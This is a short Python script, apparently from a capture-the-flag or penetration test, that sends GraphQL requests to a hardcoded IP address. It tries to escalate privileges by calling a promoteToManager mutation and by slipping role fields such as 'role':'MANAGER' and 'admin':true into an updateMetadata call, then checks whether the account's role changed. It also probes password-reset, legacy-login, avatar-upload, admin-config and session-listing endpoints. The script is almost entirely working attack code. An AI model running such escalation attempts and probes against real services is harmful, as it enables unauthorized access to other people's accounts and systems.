import urllib.request, urllib.error, json

BASE = 'http://34.100.195.217:8083/graphql'

def gql(query):
    payload = json.dumps({'query': query}).encode()
    req = urllib.request.Request(BASE, data=payload, method='POST',
                                 headers={'Content-Type': 'application/json'})
    try:
        with urllib.request.urlopen(req, timeout=8) as r:
            return r.status, r.read().decode(errors='replace')
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode(errors='replace')
    except Exception as e:
        return None, str(e)

# 1) promoteToManager naively
s, b = gql('mutation { promoteToManager { newRole } }')
print('promote naive:', s, b[:800])

# 2) me again (did it change?)
s, b = gql('{ me }')
print('me after promote attempt:', s, b[:800])

# 3) updateMetadata: try role escalation via metadataJson
for meta in [
    '{"theme":"light","notifications":true,"role":"MANAGER"}',
    '{"role":"MANAGER"}',
    '{"isManager":true}',
    '{"admin":true}',
]:
    q = 'mutation { updateMetadata(metadataJson: ' + json.dumps(meta) + ') { ok } }'
    s, b = gql(q)
    print(f'updateMetadata {meta} ->', s, b[:500])
    s2, b2 = gql('{ me }')
    print('  me now:', b2[:600])

# 4) password reset / legacy login recon (harmless probes)
for name, q in [
    ('resetPassword empty', 'mutation { resetPassword(email: "") { status } }'),
    ('legacyLogin empty', 'mutation { legacyLogin(username: "", password: "") { token } }'),
    ('uploadAvatar empty', 'mutation { uploadAvatar(filename: "", imageData: "") { url } }'),
    ('adminPanelConfig test', '{ adminPanelConfig(token: "test") }'),
    ('listActiveSessions filter test', '{ listActiveSessions(filter: "test") }'),
    ('listActiveSessions filter empty', '{ listActiveSessions(filter: "") }'),
]:
    s, b = gql(q)
    print(f'--- {name} [{s}] ---')
    print(b[:800])
